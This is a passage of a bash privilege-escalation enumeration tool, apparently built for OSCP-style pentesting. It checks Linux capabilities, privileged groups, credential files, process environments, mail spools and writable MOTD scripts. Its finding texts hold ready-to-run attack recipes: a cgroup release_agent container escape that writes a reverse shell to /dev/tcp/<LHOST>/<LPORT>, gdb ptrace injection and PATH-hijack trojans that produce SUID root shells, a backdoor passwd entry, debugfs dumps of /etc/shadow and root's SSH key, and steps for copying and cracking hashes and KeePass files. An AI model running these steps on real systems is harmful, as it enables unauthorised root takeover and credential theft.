     __BIN__ -p <ROOT_PID> -batch \
       -ex 'call (void)system("cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash")' \
       -ex detach -ex quit
     Then:  /tmp/rootbash -p
Alternative: use a C injector that does PTRACE_ATTACH + PTRACE_POKETEXT to overwrite RIP with shellcode.
EOF
)"
    body="${body//__BNAME__/$bname}"
    body="${body//__BIN__/$bin}"
    printf '%s\n' "$body"
}

_cap_exploit_sys_admin() {
    local bin="$1" bname="$2" body
    body="$(cat <<'EOF'
cap_sys_admin on __BIN__ -> an extremely broad capability (mount, bpf, many kernel ops). Near-equivalent to root.
VARIANT_A (cgroup-v1 release_agent escape, classic when a mount is possible):
  d=$(mktemp -d); mkdir -p $d/x
  __BIN__ ... mount -t cgroup -o rdma cgroup $d 2>/dev/null || mount -t cgroup -o memory cgroup $d
  echo 1 > $d/x/notify_on_release
  host=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
  echo "$host/cmd" > $d/release_agent
  printf '#!/bin/sh\nbash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1' > /cmd; chmod +x /cmd
  sh -c "echo \$\$ > $d/x/cgroup.procs"   # triggers /cmd as root on the host
VARIANT_B (bind-mount over a sensitive file / remount):
  - Mount a tmpfs over /etc, drop a crafted /etc/passwd, then su.
  - Or remount a read-only protection away:  __BIN__ ... mount -o remount,rw /
GTFOBins: check 'mount' entry. With cap_sys_admin almost any container/namespace boundary is bypassable.
EOF
)"
    body="${body//__BIN__/$bin}"
    printf '%s\n' "$body"
}

_cap_exploit_chown() {
    local bin="$1" bname="$2" body
    body="$(cat <<'EOF'
cap_chown on __BIN__ -> change ownership of ANY file to any uid/gid.
VARIANT_A (take ownership of /etc/shadow or /etc/passwd, then edit it):
  __BIN__ <uid-you-control> /etc/passwd   # e.g. chown $(id -u):$(id -g) /etc/passwd
  then: add 'hacker::0:0:root:/root:/bin/bash' (empty password field) and  su hacker
VARIANT_B (own root's SSH config to plant a key):
  __BIN__ -R $(id -u) /root/.ssh   # then write your pubkey into authorized_keys
Note: cap_chown changes ownership only; after re-owning the file you edit it with normal tools.
Pair with the actual utility's chown syntax (coreutils chown, busybox chown, etc.).
EOF
)"
    body="${body//__BIN__/$bin}"
    printf '%s\n' "$body"
}

_cap_exploit_fowner() {
    local bin="$1" bname="$2" body
    body="$(cat <<'EOF'
cap_fowner on __BIN__ -> bypass permission checks that normally require the file's owner (notably chmod/setuid bits).
VARIANT_A (make a root-owned binary SUID):
  __BIN__ ... chmod 4755 /bin/bash    # cap_fowner lets you chmod a file you do not own
  then: /bin/bash -p    -> root shell
VARIANT_B (SUID copy):
  cp /bin/bash /tmp/rootbash   (if /bin/bash readable) ; __BIN__ ... chmod u+s /tmp/rootbash ; /tmp/rootbash -p
Note: cap_fowner alone bypasses the ownership requirement for operations like chmod/utime/setxattr.
It does NOT by itself grant write to file contents - combine with cap_dac_override for that.
EOF
)"
    body="${body//__BIN__/$bin}"
    printf '%s\n' "$body"
}

_cap_exploit_net_raw() {
    local bin="$1" bname="$2" body
    body="$(cat <<'EOF'
cap_net_raw on __BIN__ -> open raw/packet sockets: sniff traffic and craft/spoof packets.
VARIANT_A (passive credential sniffing):
  __BIN__ ... tcpdump -i any -A -s0 'port 21 or port 23 or port 80 or port 110' -w /tmp/cap.pcap
  Harvest cleartext creds (FTP/Telnet/HTTP Basic/POP3) from other sessions on the box.
VARIANT_B (ARP spoof / MITM on the local segment) if the binary supports it.
Not a direct root primitive, but sniffed credentials frequently lead to lateral movement or root reuse.
EOF
)"
    body="${body//__BIN__/$bin}"
    printf '%s\n' "$body"
}

_cap_exploit_net_bind() {
    local bin="$1" bname="$2" body
    body="$(cat <<'EOF'
cap_net_bind_service on __BIN__ -> bind to privileged ports (<1024) without being root.
Low direct-escalation value. Abuse path: if a trusted service on a low port can be killed/replaced,
bind a rogue listener (e.g. a fake sshd/HTTP on :22 or :80) to phish or capture credentials.
EOF
)"
    body="${body//__BIN__/$bin}"
    printf '%s\n' "$body"
}

# =============================================================================
# 2. enum_privileged_groups
# =============================================================================
enum_privileged_groups() {
    write_section "Privileged Group Membership"

    # docker / lxd / adm are handled by their own dedicated v1.6 modules, so
    # they are intentionally NOT re-reported here.
    local groups=" $_HPE_GROUPS "   # pad so we can match whole words with spaces
    local found_any=0
    local g score title detail

    # Auto-detect the root filesystem device for the 'disk' group abuse chain.
    local rootdev
    rootdev="$(df / 2>/dev/null | awk 'NR==2{print $1}')"
    [ -z "$rootdev" ] && rootdev="/dev/sdaX"

    _grp_has() { case "$groups" in *" $1 "*) return 0 ;; *) return 1 ;; esac; }

    # ---- disk --------------------------------------------------------------
    if _grp_has disk; then
        found_any=1
        score=90
        title="user $_HPE_USER is in group 'disk'"
        detail="$(cat <<EOF
Group 'disk' grants raw read/write access to block devices -> full disk access, mode bits irrelevant.
Detected root filesystem device: $rootdev
# =========================================================
# METHOD A -- READ /etc/shadow VIA DEBUGFS (FASTEST -- TRY FIRST)
# =========================================================
  [TARGET] df -h                                  # confirm the root device
  [TARGET] debugfs $rootdev -R "cat /etc/shadow"  # dump hashes without any file-perm check
  [TARGET] debugfs $rootdev -R "cat /root/.ssh/id_rsa"   # steal root's private key
  [KALI]   hashcat -m 1800 shadow.hashes /usr/share/wordlists/rockyou.txt
# =========================================================
# METHOD B -- WRITE TO DISK / PLANT A KEY (PLAN B)
# =========================================================
  [TARGET] debugfs -w $rootdev                    # interactive; or scripted:
  [TARGET] debugfs -w $rootdev -R "rm /etc/shadow"    # DESTRUCTIVE - avoid on live systems
  Preferred non-destructive: dump root's key, or read creds, then pivot.
Note: debugfs gives offline-style access to a live filesystem; it bypasses ownership and mode entirely.
NEXT STEPS: crack hashes offline, su <user>, cat /root/proof.txt
EOF
)"
        write_growl "[group disk] $_HPE_USER (score $score)"
        write_bite "debugfs $rootdev -R \"cat /etc/shadow\""
        add_finding "P20" "PRIV_GROUP" "$score" "$title" "$detail" ""
    fi

    # ---- shadow ------------------------------------------------------------
    if _grp_has shadow; then
        found_any=1
        score=85
        title="user $_HPE_USER is in group 'shadow'"
        detail="$(cat <<'EOF'
Group 'shadow' owns /etc/shadow (mode 640 root:shadow) -> direct read of every password hash.
# =========================================================
# METHOD A -- LOOT AND CRACK HASHES (TRY FIRST)
# =========================================================
  [TARGET] cat /etc/shadow > shadow.hashes
  [KALI]   scp user@target:shadow.hashes .
  [KALI]   hashcat -m 1800 shadow.hashes /usr/share/wordlists/rockyou.txt   (-m 1800 = $6$ sha512crypt)
  [KALI]   john --wordlist=/usr/share/wordlists/rockyou.txt shadow.hashes
Crack any user's (including root's) password offline, then su/ssh as that user.
No write primitive here - it is read-only membership, but a cracked root hash = game over.
NEXT STEPS: su <user> with cracked password, then sudo -l
EOF
)"
        write_growl "[group shadow] $_HPE_USER (score $score)"
        write_bite "cat /etc/shadow   # readable via group shadow -> hashcat -m 1800"
        add_finding "P20" "PRIV_GROUP" "$score" "$title" "$detail" ""
    fi

    # ---- staff -------------------------------------------------------------
    if _grp_has staff; then
        found_any=1
        score=75
        title="user $_HPE_USER is in group 'staff'"
        detail="$(cat <<'EOF'
Group 'staff' can write to /usr/local (and often /usr/local/sbin, /usr/local/bin) on Debian-like systems.
# =========================================================
# METHOD A -- PATH HIJACK OF ROOT-RUN COMMAND (TRY FIRST)
# =========================================================
  /usr/local/sbin and /usr/local/bin usually precede /usr/sbin:/usr/bin in root's PATH.
  Drop a trojan with the name of a command root runs (cron job, login script, a sysadmin habit):
    [TARGET] printf '#!/bin/sh\ncp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash\n' > /usr/local/sbin/<cmd>
    [TARGET] chmod +x /usr/local/sbin/<cmd>
  When root next runs <cmd>, /tmp/rootbash becomes a SUID root shell:
    [TARGET] /tmp/rootbash -p
# =========================================================
# METHOD B -- OVERWRITE EXISTING /usr/local BINARY (PLAN B)
# =========================================================
  [TARGET] Overwrite a script/binary that already lives under /usr/local and is executed by root.
  Requires a root-triggered execution; pair with cron/at enumeration to find the trigger.
NEXT STEPS: whoami, cat /root/proof.txt
EOF
)"
        write_growl "[group staff] $_HPE_USER (score $score)"
        write_bite "write a PATH-hijack binary into /usr/local/sbin (precedes /usr/sbin for root)"
        add_finding "P20" "PRIV_GROUP" "$score" "$title" "$detail" ""
    fi

    # ---- kmem --------------------------------------------------------------
    if _grp_has kmem; then
        found_any=1
        score=70
        title="user $_HPE_USER is in group 'kmem'"
        detail="$(cat <<'EOF'
Group 'kmem' can read (sometimes write) /dev/mem and /dev/kmem -> direct kernel/physical memory access.
# =========================================================
# METHOD A -- SCRAPE SECRETS FROM MEMORY (TRY FIRST)
# =========================================================
  [TARGET] strings /dev/mem | grep -iE 'password|passwd|key'
  [TARGET] dd if=/dev/mem bs=1M count=256 of=/tmp/memdump.raw
  [KALI]   scp user@target:/tmp/memdump.raw .
  [KALI]   strings memdump.raw | grep -iE 'password|key|token'
  Tools: a custom reader over /dev/mem, or bulk_extractor / strings on carved regions.
# =========================================================
# METHOD B -- PATCH KERNEL MEMORY TO ESCALATE (PLAN B)
# =========================================================
  [TARGET] If write access to /dev/kmem is present:
  [TARGET] Overwrite cred structures / disable security checks (kernel-version dependent, fragile).
Prefer the read path: harvesting a root token or key from RAM is far more reliable than live patching.
NEXT STEPS: use recovered credentials to su/ssh, then sudo -l
EOF
)"
        write_growl "[group kmem] $_HPE_USER (score $score)"
        write_bite "read /dev/mem to scrape in-memory credentials and keys"
        add_finding "P20" "PRIV_GROUP" "$score" "$title" "$detail" ""
    fi

    # ---- video -------------------------------------------------------------
    if _grp_has video; then
        found_any=1
        score=50
        title="user $_HPE_USER is in group 'video'"
        detail="$(cat <<'EOF'
Group 'video' grants access to the framebuffer (/dev/fb0) and GPU devices.
# =========================================================
# METHOD A -- CAPTURE CONSOLE FRAMEBUFFER (TRY FIRST)
# =========================================================
  [TARGET] cat /dev/fb0 > /tmp/screen.raw
  [TARGET] cat /sys/class/graphics/fb0/virtual_size     # get WxH
  [TARGET] cat /sys/class/graphics/fb0/bits_per_pixel    # get bpp
  [KALI]   scp user@target:/tmp/screen.raw .
  [KALI]   ffmpeg -f rawvideo -pixel_format bgra -video_size WxH -i screen.raw out.png
May expose a root session's terminal, typed credentials, or sensitive on-screen data.
Information-disclosure only; not a direct root primitive.
NEXT STEPS: inspect screenshot for credentials, session tokens, or sensitive data
EOF
)"
        write_growl "[group video] $_HPE_USER (score $score)"
        write_bite "cat /dev/fb0 > /tmp/screen.raw   # capture local console framebuffer"
        add_finding "P20" "PRIV_GROUP" "$score" "$title" "$detail" ""
    fi

    # ---- plugdev -----------------------------------------------------------
    if _grp_has plugdev; then
        found_any=1
        score=40
        title="user $_HPE_USER is in group 'plugdev'"
        detail="$(cat <<'EOF'
Group 'plugdev' allows mounting removable/pluggable devices.
# =========================================================
# METHOD A -- SUID BINARY ON REMOVABLE MEDIA (TRY FIRST)
# =========================================================
# DETECTION COMMANDS:
#   [TARGET] id    # confirm 'plugdev' group
#   [TARGET] mount | grep -v nosuid   # find mounts without nosuid
#   [TARGET] lsblk    # list block devices
#
# [KALI]   cp /bin/bash rootbash && chmod 4755 rootbash
#          (place on USB/removable media)
# [TARGET] mount /dev/sdX /mnt/usb   # mount without nosuid
# [TARGET] /mnt/usb/rootbash -p
#
# NEXT STEPS:
#   - whoami / id (confirm root)
#   - cat /root/proof.txt
Low value on hardened hosts (removable mounts are usually nosuid,nodev). Check mount options first.
EOF
)"
        write_growl "[group plugdev] $_HPE_USER (score $score)"
        write_bite "mount an attacker-controlled fs (if not nosuid) carrying a SUID-root binary"
        add_finding "P20" "PRIV_GROUP" "$score" "$title" "$detail" ""
    fi

    if [ "$found_any" -eq 0 ]; then
        write_track "User $_HPE_USER is not a member of any extra dangerous groups (disk/shadow/staff/kmem/video/plugdev)"
    fi

    return 0
}

# ============================================================================

#   credential harvesting (history, shadow, home, /proc/environ, mail)
# ============================================================================
# =============================================================================
# Hunt-PrivEsc v1.7 - Credential Harvesting modules
#
#   enum_history_files()        - shell/db/lang history files -> creds
#   enum_shadow_readable()      - readable (not writable) /etc/shadow -> root hash
#   enum_home_interesting_files() - config/credential files under /home
#   enum_proc_environ()         - /proc/*/environ credential leaks
#   enum_mail_spool()           - readable mail spools
#
# ALL CHECKS ARE READ-ONLY. No file on the target is created or modified.
# Each function is a passive enumeration pass: it reads, greps and reports.
#
# Relies on existing v1.6 helpers (signatures as used in hunt-privesc.sh):
#   add_finding <PIVOT> <KIND> [RANK] <score> <target> <why> <exploitref>
#       score auto-maps to rank: >=90 CRITICAL, >=75 HIGH, >=50 MEDIUM, else LOW
#       <why>/<exploitref> may contain \n and literal "# " command lines
#   write_section <title>      write_track <line>     write_bite <line>
#   write_growl <line>         write_sniff <line>     write_cmd <line>
#   safe_find <timeout_secs> <find-args...>
#   check_budget               (returns non-zero when the time budget is spent)
#   $_HPE_USER  $_HPE_UID      (current username / uid)
# =============================================================================

# -----------------------------------------------------------------------------
# enum_history_files
#   Scan shell / database / language history files for credential material.
#   READ-ONLY: only reads and greps history files that are already readable.
# -----------------------------------------------------------------------------
enum_history_files() {
    write_section "Credential Hunting: Shell & Tool History"
    check_budget || { write_track "Budget exhausted - skipping history scan"; return 0; }

    # Candidate history files. ~ expands to the current user's home; the
    # /home/* glob catches other users' bash_history if it is world-readable.
    local hist_candidates=(
        "$HOME/.bash_history"
        "$HOME/.zsh_history"
        "$HOME/.sh_history"
        "$HOME/.ash_history"
        "$HOME/.mysql_history"
        "$HOME/.psql_history"
        "$HOME/.python_history"
        "$HOME/.rediscli_history"
        "$HOME/.sqlite_history"
    )
    local g
    for g in /home/*/.bash_history /home/*/.zsh_history /root/.bash_history; do
        [ -e "$g" ] && hist_candidates+=("$g")
    done

    # High-value patterns = likely a credential sitting in the history line.
    local pw_re='password|passwd|[[:space:]]-p[[:space:]]|--password|mysql[[:space:]]+-u|curl[[:space:]]+-u|wget[[:space:]].*--password|token|api[_-]?key|secret|BEGIN[[:space:]]+.*PRIVATE[[:space:]]+KEY'
    # Lower-value patterns = commands worth eyeballing even without a cleartext pw.
    local cmd_re='(^|[[:space:]])(su|sudo|ssh|scp|ftp|sftp|rsync|gpg)[[:space:]]|pass'

    local f seen_any=0
    declare -A _hist_done=()
    for f in "${hist_candidates[@]}"; do
        check_budget || { write_track "Budget exhausted mid-history-scan"; break; }
        [ -f "$f" ] || continue
        [ -r "$f" ] || continue
        # Resolve duplicates (e.g. $HOME == /home/<user>).
        local rp; rp="$(readlink -f "$f" 2>/dev/null || printf '%s' "$f")"
        [ -n "${_hist_done[$rp]:-}" ] && continue
        _hist_done[$rp]=1
        seen_any=1

        # Hits for scoring/decision.
        local pw_hits cmd_hits suspicious
        pw_hits="$(grep -aEi "$pw_re" "$f" 2>/dev/null)"
        cmd_hits="$(grep -aEi "$cmd_re" "$f" 2>/dev/null)"

        if [ -n "$pw_hits" ]; then
            # Truncate the evidence to 5 lines so the report stays readable.
            suspicious="$(printf '%s\n' "$pw_hits" | head -n 5)"
            local why="Readable history file contains password-like strings.\nSuspicious lines (max 5):\n${suspicious}"
            add_finding "P-CRED" "HISTORY_PASSWORD" 80 \
                "$f" \
                "$why" \
                "# Review the full file for cleartext credentials and reuse them:\n# cat '$f'\n# grep -aEi '$pw_re' '$f'\n# Try any recovered password against local su / sudo and remote svc with nxc:\n# su <user>    # then enter the recovered password\n# nxc ssh <TARGET> -u <user> -p '<recovered_pass>'"
        elif [ -n "$cmd_hits" ]; then
            suspicious="$(printf '%s\n' "$cmd_hits" | head -n 5)"
            add_finding "P-CRED" "HISTORY_READABLE" 40 \
                "$f" \
                "Readable history file with auth-related commands (no cleartext pw matched).\nContext lines (max 5):\n${suspicious}" \
                "# cat '$f'    # inspect manually; passwords may be split across lines / env vars"
        else
            write_track "Readable but no credential patterns: $f"
        fi
    done

    [ "$seen_any" -eq 0 ] && write_track "No readable history files found"
    return 0
}

# -----------------------------------------------------------------------------
# enum_shadow_readable
#   /etc/shadow readable (but NOT writable - writable is handled elsewhere).
#   Emits the root hash plus ready-to-run hashcat and john commands.
#   READ-ONLY: a single grep of the root line.
# -----------------------------------------------------------------------------
enum_shadow_readable() {
    write_section "Credential Hunting: /etc/shadow Readability"
    check_budget || { write_track "Budget exhausted - skipping shadow check"; return 0; }

    if [ ! -r /etc/shadow ]; then
        write_track "/etc/shadow is not readable"
        return 0
    fi
    # Writable shadow is a separate, higher-value finding owned by another module.
    if [ -w /etc/shadow ]; then
        write_track "/etc/shadow is writable - handled by the writable-shadow module, skipping here"
        return 0
    fi

    write_bite "/etc/shadow is READABLE by $_HPE_USER (uid=$_HPE_UID)"

    local root_line; root_line="$(grep '^root:' /etc/shadow 2>/dev/null)"
    if [ -z "$root_line" ]; then
        add_finding "P-CRED" "SHADOW_READABLE" 88 \
            "/etc/shadow" \
            "/etc/shadow is readable (not writable). No root hash line parsed - dump all hashes manually." \
            "# cat /etc/shadow\n# unshadow /etc/passwd /etc/shadow > /tmp/unshadowed.txt\n# john /tmp/unshadowed.txt --wordlist=/usr/share/wordlists/rockyou.txt"
        return 0
    fi

    # Field 2 is the hash. Prefix determines the algorithm / hashcat mode.
    local root_hash; root_hash="$(printf '%s' "$root_line" | cut -d: -f2)"
    local htype hc_mode jformat
    case "$root_hash" in
        '$1$'*)  htype="MD5crypt";        hc_mode="500";   jformat="md5crypt" ;;
        '$5$'*)  htype="SHA-256crypt";    hc_mode="7400";  jformat="sha256crypt" ;;
        '$6$'*)  htype="SHA-512crypt";    hc_mode="1800";  jformat="sha512crypt" ;;
        '$y$'*)  htype="yescrypt";        hc_mode="28100"; jformat="crypt" ;;
        '$2'*'$') htype="bcrypt";         hc_mode="3200";  jformat="bcrypt" ;;
        '$2'*)   htype="bcrypt";          hc_mode="3200";  jformat="bcrypt" ;;
        '!'*|'*'|'')  htype="locked/no-hash"; hc_mode=""; jformat="" ;;
        *)       htype="unknown";         hc_mode="";      jformat="" ;;
    esac

    if [ -z "$hc_mode" ]; then
        add_finding "P-CRED" "SHADOW_READABLE" 88 \
            "/etc/shadow (root hash: $htype)" \
            "/etc/shadow is readable (not writable). Root entry is '$htype' - not directly crackable, but every other user's hash is exposed.\nroot line: ${root_line}" \
            "# cat /etc/shadow    # grab crackable user hashes\n# unshadow /etc/passwd /etc/shadow > /tmp/unshadowed.txt\n# john /tmp/unshadowed.txt --wordlist=/usr/share/wordlists/rockyou.txt"
        return 0
    fi

    local why="/etc/shadow is readable (not writable). Root hash extracted - crack it offline, no write primitive required.\nhash type: ${htype} (hashcat -m ${hc_mode} / john --format=${jformat})\nroot line: ${root_line}"
    local exploit="# Save the root hash on your attack box:\n# echo '${root_hash}' > root.hash\n#\n# hashcat (GPU):\n# hashcat -m ${hc_mode} root.hash /usr/share/wordlists/rockyou.txt\n#\n# john:\n# echo 'root:${root_hash}' > root.shadow\n# john --format=${jformat} --wordlist=/usr/share/wordlists/rockyou.txt root.shadow\n# john --show --format=${jformat} root.shadow\n#\n# Or unshadow everything for all users:\n# unshadow /etc/passwd /etc/shadow > /tmp/unshadowed.txt && john /tmp/unshadowed.txt"
    add_finding "P-CRED" "SHADOW_READABLE_ROOTHASH" 88 \
        "/etc/shadow -> root ${htype} hash" \
        "$why" \
        "$exploit"
    return 0
}

# -----------------------------------------------------------------------------
# enum_home_interesting_files
#   Locate config / credential files anywhere under /home and grep the readable
#   ones for secrets. READ-ONLY: find + read, nothing written.
# -----------------------------------------------------------------------------
enum_home_interesting_files() {
    write_section "Credential Hunting: Interesting Files in /home"
    check_budget || { write_track "Budget exhausted - skipping /home file scan"; return 0; }

    [ -d /home ] || { write_track "/home does not exist"; return 0; }

    # name-glob  ->  base score (binary stores / cred files rank higher)
    # Scored 75-85 by file type; secret-pattern hits bump an item to 85.
    local names=(
        ".env:80" "wp-config.php:82" "config.php:78" ".git-credentials:85"
        ".netrc:82" ".pgpass:82" ".my.cnf:82" ".s3cfg:82"
        "credentials:80" "config.json:78" "sitemanager.xml:85"
        "passwd:75" "secrets.yml:82" "secrets.yaml:82" "id_rsa:85"
        "id_dsa:85" "id_ecdsa:85" "id_ed25519:85"
    )
    # Paths that need a directory-aware match handled explicitly below.
    #   .aws/credentials, .docker/config.json, .vnc/passwd, .config/filezilla/sitemanager.xml
    local secret_re='password|passwd|secret|api[_-]?key|token|aws_secret|access_key|BEGIN[[:space:]]+.*PRIVATE[[:space:]]+KEY|private_key'

    local n name score found_any=0
    for n in "${names[@]}"; do
        check_budget || { write_track "Budget exhausted mid /home scan"; break; }
        name="${n%%:*}"; score="${n##*:}"
        local hit
        while IFS= read -r hit; do
            [ -n "$hit" ] || continue
            found_any=1
            _cred_report_file "$hit" "$score" "$secret_re"
        done < <(safe_find 15 /home -xdev -type f -name "$name" 2>/dev/null)
    done

    # KeePass databases - any .kdbx is high value even without grepping (binary).
    local kp
    while IFS= read -r kp; do
        [ -n "$kp" ] || continue
        found_any=1
        add_finding "P-CRED" "KEEPASS_DB" 85 \
            "$kp" \
            "KeePass database found under /home. Exfiltrate and crack the master password offline." \
            "# Copy '$kp' to your attack box, then:\n# keepass2john '$(basename "$kp")' > kp.hash\n# hashcat -m 13400 kp.hash /usr/share/wordlists/rockyou.txt\n# (CVE-2023-32784: also check for a running KeePass process + memory dump)"
    done < <(safe_find 15 /home -xdev -type f -name "*.kdbx" 2>/dev/null)

    # Directory-structured credential files (path matters, not just the leaf name).
    local dirpath
    for dirpath in \
        "/.aws/credentials:85" \
        "/.docker/config.json:80" \
        "/.vnc/passwd:85" \
        "/.config/filezilla/sitemanager.xml:85" \
        "/.ssh/id_rsa:85" ; do
        local relpath="${dirpath%%:*}" dscore="${dirpath##*:}"
        local u
        while IFS= read -r u; do
            [ -n "$u" ] || continue
            local target="${u}${relpath}"
            if [ -f "$target" ]; then
                found_any=1
                _cred_report_file "$target" "$dscore" "$secret_re"
            fi
        done < <(safe_find 10 /home -xdev -maxdepth 1 -mindepth 1 -type d 2>/dev/null)
    done

    [ "$found_any" -eq 0 ] && write_track "No interesting credential files found under /home"
    return 0
}

# Internal helper: report one credential file, grepping it when readable.
# Usage: _cred_report_file <path> <base_score> <secret_regex>
_cred_report_file() {
    local path="$1" base="$2" re="$3"
    # Dedup: the same file can be reached by a name-glob and the directory
    # walk (e.g. .aws/credentials). Report each path once per run.
    declare -gA _CRED_SEEN 2>/dev/null
    local rp; rp="$(readlink -f "$path" 2>/dev/null || printf '%s' "$path")"
    [ -n "${_CRED_SEEN[$rp]:-}" ] && return 0
    _CRED_SEEN[$rp]=1
    local kind="CRED_FILE" score="$base" evidence="" why

    if [ -r "$path" ]; then
        # Grep for secrets; keep max 5 lines of evidence.
        local hits
        hits="$(grep -aEi "$re" "$path" 2>/dev/null | head -n 5)"
        if [ -n "$hits" ]; then
            score=85
            kind="CRED_FILE_SECRET"
            evidence="\nMatched lines (max 5):\n${hits}"
        fi
        why="Readable credential/config file: ${path}${evidence}"
    else
        # Found but not readable - still worth noting as an owned-file target.
        kind="CRED_FILE_UNREADABLE"
        score=$(( base > 50 ? 50 : base ))
        why="Credential/config file present but not readable by $_HPE_USER: ${path}"
    fi

    add_finding "P-CRED" "$kind" "$score" \
        "$path" \
        "$why" \
        "# cat '$path'\n# grep -aEi 'pass|secret|key|token' '$path'\n# Reuse any recovered secret: su <user> / nxc <proto> <TARGET> -u <user> -p '<pass>'"
}

# -----------------------------------------------------------------------------
# enum_proc_environ
#   Read readable /proc/[pid]/environ for credential leaks in env vars.
#   Skips our own process. READ-ONLY, each read is time-bounded.
# -----------------------------------------------------------------------------
enum_proc_environ() {
    write_section "Credential Hunting: /proc/*/environ Leaks"
    check_budget || { write_track "Budget exhausted - skipping /proc environ scan"; return 0; }

    [ -d /proc ] || { write_track "/proc not available"; return 0; }

    # Credential-bearing environment variable names.
    local env_re='(^|[^A-Z_])(PASSWORD|PASSWD|PASS|SECRET|API_?KEY|TOKEN|DB_PASS(WORD)?|MYSQL_ROOT_PASSWORD|MYSQL_PWD|POSTGRES_PASSWORD|AWS_SECRET_ACCESS_KEY|AWS_SESSION_TOKEN)='

    local self="$$" me="${BASHPID:-$$}" parent="${PPID:-0}"
    local envf pid found_any=0 scanned=0
    for envf in /proc/[0-9]*/environ; do
        check_budget || { write_track "Budget exhausted mid /proc scan"; break; }
        pid="${envf#/proc/}"; pid="${pid%/environ}"
        # Skip our own process tree to avoid reporting our own inherited env.
        [ "$pid" = "$self" ] && continue
        [ "$pid" = "$me" ] && continue
        [ "$pid" = "$parent" ] && continue
        [ -r "$envf" ] || continue
        scanned=$(( scanned + 1 ))

        # Null-delimited -> newline; time-bound the read so a stuck /proc can't hang us.
        # cat (not a "< $envf" redirect) so an open failure on a vanishing/denied
        # pid is swallowed by 2>/dev/null instead of hitting the shell's stderr.
        local content hits
        content="$(_hpe_timeout 3 cat "$envf" 2>/dev/null | tr '\0' '\n' 2>/dev/null)"
        [ -n "$content" ] || continue
        hits="$(printf '%s\n' "$content" | grep -aE "$env_re" 2>/dev/null | head -n 5)"
        [ -n "$hits" ] || continue

        found_any=1
        # Identify the owning process for context.
        local cmd=""
        [ -r "/proc/$pid/comm" ] && cmd="$(_hpe_timeout 2 cat "/proc/$pid/comm" 2>/dev/null)"
        add_finding "P-CRED" "PROC_ENVIRON_CREDS" 82 \
            "/proc/$pid/environ (${cmd:-pid $pid})" \
            "Credential-bearing environment variables are readable in pid ${pid} (${cmd:-unknown}).\nLeaked vars (max 5):\n${hits}" \
            "# tr '\\\\0' '\\\\n' < /proc/$pid/environ | grep -Ei 'pass|secret|token|key'\n# Reuse the recovered value for su / service auth (nxc <proto> <TARGET> -u <user> -p '<pass>')"
    done

    if [ "$found_any" -eq 0 ]; then
        write_track "No credential env vars found in readable /proc/*/environ (${scanned} scanned)"
    fi
    return 0
}

# -----------------------------------------------------------------------------
# enum_mail_spool
#   Check readable mail spools for credential material.
#   READ-ONLY: read + grep of mail files.
# -----------------------------------------------------------------------------
enum_mail_spool() {
    write_section "Credential Hunting: Mail Spools"
    check_budget || { write_track "Budget exhausted - skipping mail spool scan"; return 0; }

    local mail_re='password|passwd|secret|api[_-]?key|token|login|credential|user(name)?[[:space:]]*[:=]'
    local found_any=0

    # /var/mail/* and /var/spool/mail/* (one file per user).
    local mf
    for mf in /var/mail/* /var/spool/mail/*; do
        check_budget || break
        [ -f "$mf" ] || continue
        if [ -r "$mf" ]; then
            found_any=1
            local hits; hits="$(grep -aEi "$mail_re" "$mf" 2>/dev/null | head -n 5)"
            if [ -n "$hits" ]; then
                add_finding "P-CRED" "MAIL_SPOOL_CREDS" 65 \
                    "$mf" \
                    "Readable mail spool contains credential-related content.\nMatched lines (max 5):\n${hits}" \
                    "# cat '$mf'    # read the mailbox for leaked passwords / reset links / internal notes"
            else
                add_finding "P-CRED" "MAIL_SPOOL_READABLE" 50 \
                    "$mf" \
                    "Mail spool readable by $_HPE_USER (no obvious credential pattern - read it anyway for context)." \
                    "# cat '$mf'"
            fi
        fi
    done

    # Per-user Maildir (current user plus any readable /home/*/Maildir).
    local md
    for md in "$HOME/Maildir" /home/*/Maildir /var/mail/*/Maildir; do
        check_budget || break
        [ -d "$md" ] || continue
        [ -r "$md" ] || continue
        found_any=1
        local hits
        hits="$(safe_find 10 "$md" -type f \( -path '*/cur/*' -o -path '*/new/*' \) 2>/dev/null \
                | while IFS= read -r m; do [ -r "$m" ] && grep -aEil "$mail_re" "$m" 2>/dev/null; done | head -n 5)"
        if [ -n "$hits" ]; then
            add_finding "P-CRED" "MAILDIR_CREDS" 65 \
                "$md" \
                "Maildir with messages containing credential-related content.\nFiles with matches (max 5):\n${hits}" \
                "# grep -raEi 'pass|secret|token|login' '$md'    # read flagged messages for leaked creds"
        else
            write_track "Maildir readable, no credential patterns: $md"
        fi
    done

    [ "$found_any" -eq 0 ] && write_track "No readable mail spools found"
    return 0
}

# ============================================================================

#   writable files (MOTD, /etc critical, sudo LD_PRELOAD, needrestart)
# ============================================================================
# =============================================================================
# writable_files module
# -----------------------------------------------------------------------------
# READ-ONLY privilege-escalation enumeration module (OSCP-compliant).
#
#   * 100% read-only: only `-w` permission tests, `sudo -l` parsing and package
#     version lookups are performed.
#   * NEVER modifies a file, writes a payload, or executes an exploit.
#   * All operator guidance embedded in findings is COMMENTED reference only.
#
# Depends on the harness helpers (defined elsewhere):
#   add_finding "PIVOT" "KIND" SCORE "TARGET" "WHY" "EXPLOITREF"
#   write_section / write_track / write_growl / write_bite
#   check_budget
#   ver_lt   (returns 0 if $1 is a lower version than $2)
#   $_HPE_USER  (current enumerating non-root user)
# =============================================================================

# -----------------------------------------------------------------------------
# 1. enum_writable_motd
#    Message-of-the-Day / profile script directories are executed with elevated
#    context on login or SSH connection. A writable script there is a direct
#    root escalation path.
# -----------------------------------------------------------------------------
enum_writable_motd() {
    check_budget || return 0
    write_section "Writable MOTD / profile scripts"

    local _dir _f _found=0
    local -a _motd_dirs=(
        "/etc/update-motd.d"
        "/etc/profile.d"
    )

    for _dir in "${_motd_dirs[@]}"; do
        [ -d "$_dir" ] || continue
        write_track "scanning ${_dir}/"

        # Read-only directory listing; no file is touched.
        for _f in "$_dir"/*; do
            [ -e "$_f" ] || continue
            [ -f "$_f" ] || continue

            if [ -w "$_f" ]; then
                _found=1
                write_bite "writable: ${_f}"
                add_finding \
                    "LINUX" \
                    "WRITABLE_MOTD" \
                    93 \
                    "$_f" \
